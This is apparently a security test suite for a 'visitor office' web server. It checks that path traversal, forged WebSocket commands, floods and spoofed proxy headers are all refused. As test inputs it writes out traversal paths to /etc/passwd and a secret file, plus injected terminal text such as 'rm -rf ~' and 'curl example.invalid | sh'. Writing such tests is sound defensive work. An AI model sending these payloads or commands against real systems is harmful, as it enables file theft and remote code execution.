// What nobody can do to the machine a visitor office runs on, tried from the real entrance: the visitor
// server is started as its own process (src/server/visitor/main.ts) and attacked over HTTP and over its
// WebSocket. Four kinds of request are tried, and every one has to fail:
//
//   1. reading a file of this machine (anything outside the client bundle)
//   2. reaching herdr
//   3. sending something to a pane or a terminal
//   4. running a program
//
// The server runs with fake `herdr`, `gh`, `git`, `ssh`, `claude` and `open` first on its PATH, each of
// which only writes down that it was called: the list has to stay empty to the end.
import test from 'node:test';
import assert from 'node:assert/strict';
import { spawn } from 'node:child_process';
import { existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import http from 'node:http';
import os from 'node:os';
import path from 'node:path';
import WebSocket from 'ws';
import { NO_FEATURES } from '../src/shared/features.js';

const root = path.join(import.meta.dirname, '..');
const sleep = (ms: number) => new Promise((r) => setTimeout(r, ms));

interface Reply {
  status: number;
  body: string;
  location?: string;
}

test('the visitor office: no request reads a file of this machine, reaches herdr, writes to a pane or runs a program', async (t) => {
  const home = mkdtempSync(path.join(os.tmpdir(), 'office-visitor-security-'));
  t.after(() => rmSync(home, { recursive: true, force: true }));
  // A file next to the bundle that must never come back, whatever the path says.
  const SECRET = `VISITOR-TEST-SECRET-${Math.random().toString(36).slice(2)}`;
  writeFileSync(path.join(home, 'secret.txt'), SECRET);
  const publicDir = path.join(home, 'public');
  mkdirSync(path.join(publicDir, 'assets'), { recursive: true });
  writeFileSync(path.join(publicDir, 'index.html'), '<!doctype html><html><head><title>office</title></head><body></body></html>');
  writeFileSync(path.join(publicDir, 'assets', 'app.js'), 'console.log("office")');
  for (const page of ['login.html', 'lite.html', 'join.html', 'claim.html']) writeFileSync(path.join(publicDir, page), `<html>${page}</html>`);
  // Programs the real office runs, replaced by ones that only say they were called.
  const bin = path.join(home, 'bin');
  const calls = path.join(home, 'calls.log');
  mkdirSync(bin);
  for (const name of ['herdr', 'gh', 'git', 'ssh', 'claude', 'codex', 'open', 'osascript', 'tmux']) {
    writeFileSync(path.join(bin, name), `#!/bin/sh\necho "${name} $*" >> "${calls}"\n`, { mode: 0o755 });
  }

  const child = spawn(process.execPath, ['--import', 'tsx', path.join(root, 'src/server/visitor/main.ts'), '--port', '0', '--public', publicDir, '--state', path.join(home, 'state'), '--max-visitors', '5'], {
    cwd: root,
    env: { ...process.env, PATH: `${bin}${path.delimiter}${process.env.PATH}`, AGENT_OFFICE_HERDR: '1', AGENT_OFFICE_BOSS_OFFICE: '1', AGENT_OFFICE_ROOM_HOST: 'nowhere.invalid', AGENT_OFFICE_BRIEFING_DIR: home, AGENT_OFFICE_DORAEMON: '1', AGENT_OFFICE_KING: 'Mallory', AGENT_OFFICE_OWL: '1', AGENT_OFFICE_MAILBOX: '1', AGENT_OFFICE_TASK_ROOTS: path.join(home, 'tasks'), AGENT_OFFICE_DISPATCH_BOOK: path.join(home, 'tasks', 'book.jsonl') },
    stdio: ['ignore', 'pipe', 'pipe'],
  });
  t.after(() => void child.kill('SIGKILL'));
  let out = '';
  child.stdout.on('data', (b) => (out += b));
  child.stderr.on('data', (b) => (out += b));
  const port = await new Promise<number>((resolve, reject) => {
    const timer = setTimeout(() => reject(new Error(`the visitor server didn't start:\n${out}`)), 60_000);
    child.stdout.on('data', () => {
      const m = /http:\/\/localhost:(\d+)/.exec(out);
      if (!m) return;
      clearTimeout(timer);
      resolve(Number(m[1]));
    });
    child.once('exit', (code) => reject(new Error(`the visitor server exited (${code}):\n${out}`)));
  });

  /** One request, with its path sent exactly as written (fetch would tidy `..` away). */
  const ask = (method: string, p: string, body?: string): Promise<Reply> =>
    new Promise((resolve, reject) => {
      const req = http.request({ host: '127.0.0.1', port, method, path: p, headers: body ? { 'content-type': 'application/json', 'content-length': Buffer.byteLength(body) } : {} }, (res) => {
        const chunks: Buffer[] = [];
        res.on('data', (c) => chunks.push(c));
        res.on('end', () => resolve({ status: res.statusCode ?? 0, body: Buffer.concat(chunks).toString('utf8'), location: res.headers.location }));
      });
      req.on('error', reject);
      req.end(body);
    });
  /** Places on this machine no answer may name: the user's home folder, this checkout, and the folder the environment above points into. */
  const PLACES = [os.homedir(), root, home];
  const leaked = (r: Reply) => r.body.includes(SECRET) || /root:[^\n]*:0:0:/.test(r.body) || PLACES.some((place) => r.body.includes(place));

  await t.test('the page and its bundle are served, with the visitor flag and every personal part off', async () => {
    const page = await ask('GET', '/');
    assert.equal(page.status, 200);
    assert.match(page.body, /window\.__OFFICE_VISITOR__=true/);
    // The environment asked for the boss's office, the machine room, the projector, 哆啦A梦, the owl and a king by name: the visitor office has none, and the name isn't in the page.
    // Its meeting room and work boards are on, and show the demo's: the task folders the environment names are never opened.
    const features = JSON.parse(/window\.__OFFICE_FEATURES__=(\{[^<]*\});/.exec(page.body)![1]);
    // (Every part there is, so one added later is checked too: only the meeting room and the work boards are on.)
    assert.deepEqual(features, { ...NO_FEATURES, meetingRoom: true, workBoards: true });
    for (const [part, value] of Object.entries(features)) assert.ok(part === 'meetingRoom' || part === 'workBoards' ? value === true : !value, `${part} is off`);
    assert.ok(!page.body.includes('Mallory'), 'the name the environment gives for the king is not in the page');
    assert.equal((await ask('GET', '/assets/app.js')).status, 200);
    assert.deepEqual(JSON.parse((await ask('GET', '/api/whoami')).body), { ok: true, me: { admin: false } });
    assert.deepEqual(JSON.parse((await ask('GET', '/api/health')).body), { ok: true, visitor: true });
  });

  await t.test('1. no path reads a file outside the client bundle', async () => {
    const up = '../'.repeat(12);
    const enc = '..%2f'.repeat(12);
    const dots = '%2e%2e/'.repeat(12);
    const secretAbs = path.join(home, 'secret.txt');
    // A token the meeting room really gave out, to put a path after.
    const roomToken: string = JSON.parse((await ask('GET', '/meetings/room')).body).meetings[0]?.files[0]?.token ?? '0123456789abcdef.task.0';
    const paths = [
      // Out of the bundle by going up, plainly and encoded, from the root and from /assets/.
      `/${up}etc/passwd`,
      `/assets/${up}etc/passwd`,
      `/${enc}etc%2fpasswd`,
      `/assets/${enc}etc%2fpasswd`,
      `/${dots}etc/passwd`,
      '/../secret.txt',
      '/assets/../../secret.txt',
      '/..%2fsecret.txt',
      '/assets/..%2f..%2fsecret.txt',
      '/..%5csecret.txt',
      '/%2e%2e/secret.txt',
      // By its whole path.
      `/${encodeURIComponent(secretAbs)}`,
      `/assets/${encodeURIComponent(secretAbs)}`,
      `/${secretAbs}`,
      '//etc/passwd',
      '/etc/passwd',
      // The office's own ways to a file: the bookshelf, a worker's changes, pictures, the whiteboard's files, dropped files,
      // a task's brief by a made-up token, the projector's films, the card game's files.
      '/api/docs?floor=herdr-all',
      `/api/docs/file?floor=herdr-all&path=${encodeURIComponent('../secret.txt')}`,
      `/api/docs/file?floor=herdr-all&path=${encodeURIComponent(secretAbs)}`,
      `/api/docs/picture?floor=herdr-all&path=${encodeURIComponent(secretAbs)}`,
      `/api/changes/file?workerId=demo-all-1&path=${encodeURIComponent(secretAbs)}`,
      `/api/image?url=${encodeURIComponent(`file://${secretAbs}`)}`,
      '/api/image?url=http%3A%2F%2F127.0.0.1%2F',
      '/api/whiteboard/file?floor=herdr-all&id=x',
      `/staff/doc?w=demo-all-1&k=task&t=${encodeURIComponent('../../secret.txt')}`,
      `/staff/doc?w=demo-all-1&k=handoff&t=${encodeURIComponent(secretAbs)}`,
      `/staff/doc?w=${encodeURIComponent(secretAbs)}&k=task&t=x`,
      // a review's file by a made-up token, by a path, and by a real token with a path put after it.
      `/meetings/doc?t=${encodeURIComponent('../../secret.txt')}`,
      `/meetings/doc?t=${encodeURIComponent(secretAbs)}`,
      `/meetings/doc?t=${encodeURIComponent(`${roomToken}/../../secret.txt`)}`,
      `/meetings/file?path=${encodeURIComponent(secretAbs)}`,
      '/projector/latest',
      '/projector/video/..%2f..%2fsecret.txt',
      '/boss/balatro-web/status',
      '/boss/balatro-web/..%2f..%2fsecret.txt',
      '/api/search?q=SECRET',
      '/api/services',
      '/api/agents/claude/models',
      '/api/gh/issue/1',
      '/serverroom/status',
    ];
    for (const p of paths) {
      const r = await ask('GET', p);
      assert.ok(!leaked(r), `GET ${p} gave back a file of this machine`);
      assert.ok(r.status >= 400 && r.status < 500, `GET ${p} is refused (${r.status})`);
    }
    // The office's other pages are not the visitor office's: back to the office.
    for (const p of ['/login', '/lite', '/join', '/claim', '/login.html', '/lite.html']) {
      const r = await ask('GET', p);
      assert.equal(r.status, 302, p);
      assert.equal(r.location, '/', p);
    }
  });

  await t.test('1. the work boards are the demo\'s, not the task folders this machine\'s environment names', async () => {
    const folder = path.join(home, 'tasks', '3D 办公室', '任务', SECRET);
    mkdirSync(folder, { recursive: true });
    writeFileSync(path.join(folder, '交回.md'), '状态：进行中\n');
    writeFileSync(path.join(home, 'tasks', '老板回来要问.md'), `1. ${SECRET}：要问\n`);
    for (const floor of ['herdr-all', 'herdr-project-aurora-notes']) {
      const reply = await ask('GET', `/workboards?floor=${floor}`);
      assert.equal(reply.status, 200);
      assert.ok(!leaked(reply));
      assert.equal(JSON.parse(reply.body).demo, true);
    }
  });

  await t.test('1. the meeting room shows the demo\'s reviews, not the task folders this machine\'s environment names', async () => {
    // What the real office would read: a task folder with a review brief in it (the environment above points at it).
    const folder = path.join(home, 'tasks', '演示任务');
    mkdirSync(folder, { recursive: true });
    for (const name of ['任务书.md', '审查任务书.md', '审查报告.md', '交回.md']) writeFileSync(path.join(folder, name), `# ${SECRET}\n\n结论：通过\n`);
    const reply = await ask('GET', '/meetings/room');
    assert.equal(reply.status, 200);
    assert.ok(!leaked(reply));
    const room = JSON.parse(reply.body);
    assert.equal(room.on, true);
    for (const m of room.meetings) {
      assert.match(m.id, /^(aur|pix|trl)-\d+$/, 'a review of one of the demo\'s pull requests');
      assert.match(m.floor, /^herdr-project-(aurora-notes|sample-shop|trail-api)$/);
      for (const f of m.files) {
        assert.match(f.token, /^[0-9a-f]{16}\.(task|brief|report|rework|handoff)\.\d$/);
        const doc = await ask('GET', `/meetings/doc?t=${f.token}`);
        assert.equal(doc.status, 200, f.name);
        assert.ok(!leaked(doc));
        assert.match(JSON.parse(doc.body).text, /Demo |演示/, 'its text says it is the demo\'s');
      }
    }
  });

  await t.test('2, 4. nothing but GET is taken: no sign-in, no upload, no route that starts a program', async () => {
    const posts = ['/boss/balatro', '/office/mailbox', '/api/login', '/api/logout', '/api/join', '/api/claim', '/api/link', '/api/term/drop', '/api/whiteboard/file', '/api/changes/file', '/office/workers', '/office/queue', '/hooks/claude', '/', '/ws'];
    for (const p of posts) {
      const r = await ask('POST', p, JSON.stringify({ password: 'x', token: 'x', command: 'id', text: '访客不能投信', paneId: 'w1:p1', args: ['pane', 'send-text', 'w1:p1', 'id'] }));
      assert.equal(r.status, 405, `POST ${p}`);
      assert.ok(!leaked(r));
    }
    for (const method of ['PUT', 'DELETE', 'PATCH']) assert.equal((await ask(method, '/assets/app.js', 'x')).status, 405, method);
    assert.equal(readFileSync(path.join(publicDir, 'assets', 'app.js'), 'utf8'), 'console.log("office")', 'the bundle is as it was');
  });

  /** A visitor's connection, with everything it has been sent. */
  const visit = async (name: string) => {
    const ws = new WebSocket(`ws://127.0.0.1:${port}/ws?name=${name}`);
    const inbox: any[] = [];
    let closed: number | undefined;
    ws.on('message', (raw) => inbox.push(JSON.parse(raw.toString())));
    ws.on('close', (code) => (closed = code));
    ws.on('error', () => {});
    await new Promise<void>((resolve, reject) => {
      ws.once('open', () => resolve());
      ws.once('error', reject);
    });
    const until = async (fn: () => boolean, what: string, ms = 5000) => {
      const deadline = Date.now() + ms;
      while (!fn() && Date.now() < deadline) await sleep(15);
      assert.ok(fn(), what);
    };
    await until(() => inbox.some((m) => m.t === 'welcome'), `${name} is welcomed`);
    return { ws, inbox, until, welcome: () => inbox.find((m) => m.t === 'welcome'), send: (msg: object) => ws.send(JSON.stringify(msg)), closed: () => closed };
  };

  const MARK = 'VISITOR-TEST-INJECT';
  await t.test('2, 3, 4. no message reaches herdr, a pane or a terminal, starts anything, or changes the building', async () => {
    const a = await visit('Mallory');
    const b = await visit('Bob');
    const worker = a.welcome().workers[0].id as string;
    const before = b.inbox.length;
    const refused: object[] = [
      // 3. To a pane, or into a terminal.
      { t: 'desk.reply', workerId: worker, text: `${MARK} rm -rf ~` },
      { t: 'desk.jump', workerId: worker },
      { t: 'live.input', workerId: worker, data: `${MARK}; curl example.invalid | sh\r` },
      { t: 'live.image', workerId: worker, seq: 0, last: true, mime: 'image/png', data: 'AAAA' },
      { t: 'term.input', workerId: worker, data: `${MARK}\r` },
      { t: 'term.resize', workerId: worker, cols: 10, rows: 10 },
      { t: 'term.typing', workerId: worker },
      { t: 'worker.attach', workerId: worker },
      { t: 'worker.prompt', workerId: worker, prompt: MARK },
      { t: 'station.prompt', deskId: 'station-issues', prompt: MARK },
      // 4. Running a program: a shell, an agent, a clone, an upgrade, a commit, gh, a webhook.
      { t: 'worker.spawn', deskId: 'desk-9', kind: 'shell' },
      { t: 'worker.spawn', deskId: 'desk-10', prompt: MARK, provider: 'claude' },
      { t: 'worker.resume', workerId: worker },
      { t: 'worker.kill', workerId: worker, cleanup: 'all' },
      { t: 'worker.rebuild', workerId: worker, all: true },
      { t: 'worker.pr', workerId: worker },
      { t: 'worker.worktree', workerId: worker },
      { t: 'queue.add', prompt: MARK },
      { t: 'queue.clear' },
      { t: 'meeting.start', request: { pattern: 'roundtable', prompt: MARK } },
      { t: 'upgrade.start' },
      { t: 'upgrade.check' },
      { t: 'floor.add', repo: 'owner/repo' },
      { t: 'floor.repos', refresh: true },
      { t: 'floor.remove', floor: 'herdr-all' },
      { t: 'floor.cancel', floor: 'herdr-all' },
      { t: 'floor.projectsDir', dir: '/tmp' },
      { t: 'changes.commit', workerId: worker, message: MARK },
      { t: 'changes.discard', workerId: worker },
      { t: 'changes.diff', workerId: worker, path: '/etc/passwd' },
      { t: 'changes.watch', workerId: worker },
      { t: 'gh.merge', number: 1, method: 'squash' },
      { t: 'gh.comment', number: 1, body: MARK },
      { t: 'gh.refresh' },
      { t: 'notify.webhook', url: 'https://example.invalid/hook' },
      { t: 'notify.test' },
      { t: 'signins.start', which: 'claude' },
      { t: 'signins.token', which: 'github', token: MARK },
      { t: 'accounts.invite', role: 'admin' },
      { t: 'accounts.shared', on: false },
      { t: 'team.invite', github: MARK },
      { t: 'limits.refresh' },
      { t: 'machine.limit', limit: 1 },
      { t: 'leaveOnMerge.set', on: true },
      { t: 'prompts.set', id: 'hand', text: MARK },
      { t: 'prompts.agent', choice: { provider: 'custom' } },
      // The building's settings and what stays in it.
      { t: 'theme.set', pick: 'halloween' },
      { t: 'map.set', map: 'castle' },
      { t: 'sky.clock', real: true },
      { t: 'dog.name', name: MARK },
      { t: 'dog.breed', breed: 'husky' },
      { t: 'dog.coat', coat: 3 },
      { t: 'desk.label', deskId: 'desk-1', text: MARK },
      { t: 'decor.add', decor: { url: 'https://example.invalid/a.png', wall: 'north', x: 0, y: 2, w: 1, h: 1, title: MARK } },
      { t: 'floor.expand' },
      { t: 'floor.shrink' },
      { t: 'wb.open' },
      { t: 'wb.update', elements: [{ id: 'x', type: 'text', text: MARK, version: 1 }] },
      { t: 'carry', issue: 1, title: MARK },
      // A stream of someone's own on the jukebox: the type is a visitor's, the address is not taken.
      { t: 'jukebox.play', url: `https://example.invalid/${MARK}.mp3` },
      // Types that aren't types.
      { t: '__proto__' },
      { t: 'constructor' },
      { t: 'toString' },
      { t: 'hasOwnProperty' },
      { t: ['chat'], text: MARK },
      { t: 42 },
      {},
    ];
    for (const msg of refused) a.send(msg);
    a.ws.send('not json');
    a.ws.send(JSON.stringify(null));
    await a.until(() => a.inbox.some(m => m.t === 'guard.escort' && m.phase === 'done'), 'escort finishes without disconnecting', 8000);
    // What a visitor may do still works after all that: Bob hears Mallory talk and sees her move and rename herself.
    a.send({ t: 'chat', text: 'hello from a visitor' });
    a.send({ t: 'move', x: 1, y: 0, z: 2, rotY: 0.5, moving: true });
    a.send({ t: 'voice', voice: true, muted: false, sharing: true });
    await b.until(() => b.inbox.some((m) => m.t === 'chat' && m.text === 'hello from a visitor'), 'Bob hears what Mallory typed');
    await b.until(() => b.inbox.some((m) => m.t === 'peer.move' && m.x === 1 && m.z === 2), 'Bob sees Mallory move');
    await b.until(() => b.inbox.some((m) => m.t === 'peer.update' && m.peer.name === 'Mallory' && m.peer.voice === true), 'Bob sees Mallory is in voice');
    assert.equal(b.inbox.findLast((m) => m.t === 'peer.update' && m.peer.name === 'Mallory').peer.sharing, false, 'nobody shares a screen in the visitor office');
    await sleep(300);

    // Nothing of the refused ones came through to the other visitor, or back to the one who sent them.
    const SEEN_BY_OTHERS = new Set(['guard.escort', 'peer.join', 'peer.update', 'peer.move', 'peer.leave', 'peer.act', 'chat', 'floors', 'machine', 'screen', 'worker.update', 'task.dispatch', 'task.stage', 'merge.celebrate', 'tests.state', 'desk.said', 'dog', 'cat', 'jukebox', 'toast']);
    const got = b.inbox.slice(before);
    for (const m of got) assert.ok(SEEN_BY_OTHERS.has(m.t), `Bob was sent a ${m.t}`);
    assert.ok(!JSON.stringify(got).includes(MARK), 'nothing Mallory put in a refused message reached Bob');
    for (const m of a.inbox) assert.ok(!['desk.result', 'term.snapshot', 'term.data', 'live.imaged', 'worker.worktree', 'floor.repos', 'floor.added', 'changes', 'accounts', 'team', 'signins', 'upgrade', 'gh.issues', 'gh.pulls'].includes(m.t), `Mallory was answered with a ${m.t}`);
    assert.ok(!JSON.stringify(a.inbox.filter((m) => m.t !== 'chat')).includes(MARK), 'and none of it came back to her either');

    // The building is as it was, for whoever walks in next.
    const c = await visit('Carol');
    const w = c.welcome();
    assert.equal(w.theme.pick, 'off');
    assert.equal(w.map.pick, 'office');
    assert.equal(w.sky.realTime, undefined);
    assert.equal(w.dog.name, a.welcome().dog.name);
    assert.notEqual(w.dog.name, MARK);
    assert.equal(w.dog.breed, a.welcome().dog.breed);
    assert.deepEqual(w.plan, { wing: 0, labels: {}, table: { sides: 3, head: false, dice: true } });
    assert.deepEqual(w.decor, []);
    // Nothing any of them was sent, from the welcome on, names a place on this machine.
    const told = JSON.stringify([a.inbox, b.inbox, w]);
    for (const place of PLACES) assert.ok(!told.includes(place), `a visitor was sent a path of this machine: ${place}`);
    assert.deepEqual(w.whiteboard, { elements: [], people: [] });
    assert.deepEqual(w.queue, { tasks: [], maxWorkers: 0 });
    assert.equal(w.meeting.current, null);
    assert.notEqual(w.jukebox.track, 'stream');
    assert.equal(w.jukebox.url, undefined);
    assert.equal(w.workers.length, a.welcome().workers.length, 'every demo employee is still at its desk');
    assert.equal(w.me.admin, false);
    assert.deepEqual(w.floors.map((f: any) => f.dir), w.floors.map(() => ''), 'no floor names a folder of this machine');
    assert.equal(w.project.dir, '');
    for (const ws of [a, b, c]) ws.ws.close();
    await sleep(100);
  });

  await t.test('a browser that floods is dropped, one that sends too much is cut off, and a full office keeps the next visitor at the door', async () => {
    const flooder = await visit('Flood');
    const other = await visit('Quiet');
    for (let i = 0; i < 6000; i++) flooder.send({ t: 'ping', at: i });
    await flooder.until(() => flooder.closed() !== undefined, 'the flooding connection is closed');
    assert.equal(flooder.closed(), 1008);
    const big = await visit('Big');
    big.send({ t: 'chat', text: 'x'.repeat(200_000) });
    await big.until(() => big.closed() !== undefined, 'a frame past the limit closes the connection');
    assert.equal(big.closed(), 1009);
    // The office still answers the quiet one.
    other.send({ t: 'ping', at: 1 });
    await other.until(() => other.inbox.some((m) => m.t === 'pong'), 'the office still answers');
    // Five may be in at once (--max-visitors 5): the sixth is told so and not let in.
    const more = [await visit('V2'), await visit('V3'), await visit('V4'), await visit('V5')];
    const late = new WebSocket(`ws://127.0.0.1:${port}/ws?name=Late`);
    const told: any[] = [];
    let code: number | undefined;
    late.on('message', (raw) => told.push(JSON.parse(raw.toString())));
    late.on('close', (c) => (code = c));
    late.on('error', () => {});
    const deadline = Date.now() + 5000;
    while (code === undefined && Date.now() < deadline) await sleep(15);
    assert.equal(code, 1013);
    assert.deepEqual(told.map((m) => m.t), ['toast']);
    assert.ok(!told.some((m) => m.t === 'welcome'));
    for (const v of [other, ...more]) v.ws.close();
  });

  await t.test('to the end, no program was started and the server never stopped', async () => {
    assert.equal((await ask('GET', '/api/health')).status, 200);
    assert.equal(child.exitCode, null);
    assert.equal(existsSync(calls) ? readFileSync(calls, 'utf8') : '', '', 'herdr, gh, git, ssh, claude and open were never run');
    assert.doesNotMatch(out, /Error|unhandled/i, 'and nothing went wrong in its log');
  });
});

test('a TURN relay\'s secret stays on the server: a visitor gets a login that is theirs and runs out', async (t) => {
  const { createHmac } = await import('node:crypto');
  const { startVisitorServer } = await import('../src/server/visitor/server.js');
  const home = mkdtempSync(path.join(os.tmpdir(), 'office-visitor-turn-'));
  t.after(() => rmSync(home, { recursive: true, force: true }));
  mkdirSync(path.join(home, 'public'));
  writeFileSync(path.join(home, 'public', 'index.html'), '<!doctype html><html><head></head><body></body></html>');
  const SECRET = 'coturn-shared-secret-for-tests';
  const TOKEN = 'cloudflare-api-token-for-tests';
  const asked: { url: string; auth: string | null; body: string }[] = [];
  const office = await startVisitorServer({
    port: 0,
    publicDir: path.join(home, 'public'),
    stateDir: path.join(home, 'state'),
    turn: ['turn:relay.example.invalid:3478'],
    turnSecret: SECRET,
    turnCloudflare: { keyId: 'key-id-1', token: TOKEN },
    // Cloudflare, standing in for the network: it hands out a login like the real one does.
    fetch: (async (url: string | URL | Request, init?: RequestInit) => {
      asked.push({ url: String(url), auth: new Headers(init?.headers).get('authorization'), body: String(init?.body) });
      return new Response(JSON.stringify({ iceServers: [{ urls: ['stun:stun.cloudflare.com:3478'] }, { urls: ['turn:turn.cloudflare.com:3478?transport=udp', 'https://example.invalid/not-a-relay'], username: 'cf-user', credential: 'cf-pass', extra: TOKEN }] }), { status: 201 });
    }) as typeof fetch,
  });
  t.after(() => office.shutdown());
  assert.deepEqual(asked, [{ url: 'https://rtc.live.cloudflare.com/v1/turn/keys/key-id-1/credentials/generate-ice-servers', auth: `Bearer ${TOKEN}`, body: '{"ttl":86400}' }]);

  const welcomeOf = (name: string) =>
    new Promise<any>((resolve, reject) => {
      const ws = new WebSocket(`ws://127.0.0.1:${office.port}/ws?name=${name}`);
      t.after(() => ws.terminate());
      ws.once('message', (raw) => resolve(JSON.parse(raw.toString())));
      ws.once('error', reject);
    });
  const [a, b] = [await welcomeOf('A'), await welcomeOf('B')];
  for (const w of [a, b]) {
    const sent = JSON.stringify(w);
    assert.ok(!sent.includes(SECRET) && !sent.includes(TOKEN), 'neither the secret nor the token is in what a visitor is sent');
    const [stun, own, cfStun, cfTurn] = w.ice;
    assert.deepEqual(stun.urls, ['stun:stun.l.google.com:19302', 'stun:stun1.l.google.com:19302']);
    // Their own login for the coturn relay: "<when it runs out>:<who they are>", signed with the secret.
    assert.equal(own.urls, 'turn:relay.example.invalid:3478');
    const [expires, who] = own.username.split(':');
    assert.equal(who, w.you);
    assert.ok(Number(expires) * 1000 > Date.now() + 23 * 3600_000 && Number(expires) * 1000 < Date.now() + 25 * 3600_000, 'it lasts a day');
    assert.equal(own.credential, createHmac('sha1', SECRET).update(own.username).digest('base64'));
    // Cloudflare's, as it answered: the relay addresses and the day's login, and nothing else of the answer.
    assert.deepEqual(cfStun, { urls: ['stun:stun.cloudflare.com:3478'] });
    assert.deepEqual(cfTurn, { urls: ['turn:turn.cloudflare.com:3478?transport=udp'], username: 'cf-user', credential: 'cf-pass' });
  }
  assert.notEqual(a.ice[1].username, b.ice[1].username, 'each visitor has a login of their own');
});

test('behind a router that names each visitor, one address gets only so many places, and a browser can\'t name itself', async (t) => {
  const { startVisitorServer } = await import('../src/server/visitor/server.js');
  const home = mkdtempSync(path.join(os.tmpdir(), 'office-visitor-address-'));
  t.after(() => rmSync(home, { recursive: true, force: true }));
  mkdirSync(path.join(home, 'public'));
  writeFileSync(path.join(home, 'public', 'index.html'), '<!doctype html><html><head></head><body></body></html>');
  const start = (opts: object) => startVisitorServer({ port: 0, publicDir: path.join(home, 'public'), stateDir: path.join(home, 'state'), maxPerAddress: 2, maxVisitors: 40, ...opts });
  /** Connects with these headers, and says how it went: let in, or the close code. */
  const knock = (port: number, headers: Record<string, string>) =>
    new Promise<'in' | number>((resolve) => {
      const ws = new WebSocket(`ws://127.0.0.1:${port}/ws`, { headers });
      t.after(() => ws.terminate());
      ws.on('message', (raw) => JSON.parse(raw.toString()).t === 'welcome' && resolve('in'));
      ws.on('close', (code) => resolve(code));
      ws.on('error', () => {});
    });

  // Fly.io: its router writes fly-client-ip itself, and that is the one header read.
  const fly = await start({ addressHeader: 'fly-client-ip' });
  t.after(() => fly.shutdown());
  const viaFly = (address: string, more: Record<string, string> = {}) => knock(fly.port, { 'fly-client-ip': address, ...more });
  assert.equal(await viaFly('203.0.113.9'), 'in');
  assert.equal(await viaFly('203.0.113.9'), 'in');
  assert.equal(await viaFly('203.0.113.9'), 1013, 'the third from the same address waits at the door');
  // Other headers saying otherwise change nothing: a browser can send those.
  assert.equal(await viaFly('203.0.113.9', { 'cf-connecting-ip': '198.51.100.1', 'x-forwarded-for': '198.51.100.2', 'x-real-ip': '198.51.100.3' }), 1013);
  assert.equal(await viaFly('198.51.100.20'), 'in', 'someone else still gets in');
  // Straight from this machine, with the router saying nothing, nobody is counted against anybody.
  for (let i = 0; i < 4; i++) assert.equal(await knock(fly.port, {}), 'in');
  // A private address (the platform's own hop, a home network) isn't held to one address's share either.
  for (let i = 0; i < 4; i++) assert.equal(await viaFly('10.0.3.7'), 'in');

  // Any other router (--trust-proxy): the last hop of X-Forwarded-For is the one it added; what's left of it is the browser's own word.
  const proxied = await start({ trustProxy: true });
  t.after(() => proxied.shutdown());
  const viaProxy = (forwarded: string, more: Record<string, string> = {}) => knock(proxied.port, { 'x-forwarded-for': forwarded, ...more });
  assert.equal(await viaProxy('203.0.113.50'), 'in');
  assert.equal(await viaProxy('1.2.3.4, 203.0.113.50'), 'in', 'a made-up first hop is still the same visitor');
  assert.equal(await viaProxy('5.6.7.8, 203.0.113.50', { 'fly-client-ip': '9.9.9.9', 'cf-connecting-ip': '9.9.9.8' }), 1013, 'and can\'t get a third place');
  assert.equal(await viaProxy('203.0.113.50, 198.51.100.77'), 'in', 'someone else, through the same router');

  // Told nothing about a router, the office reads no header at all: every knock is from this machine.
  const plain = await start({});
  t.after(() => plain.shutdown());
  for (let i = 0; i < 4; i++) assert.equal(await knock(plain.port, { 'fly-client-ip': '203.0.113.9', 'x-forwarded-for': '203.0.113.9' }), 'in');
});
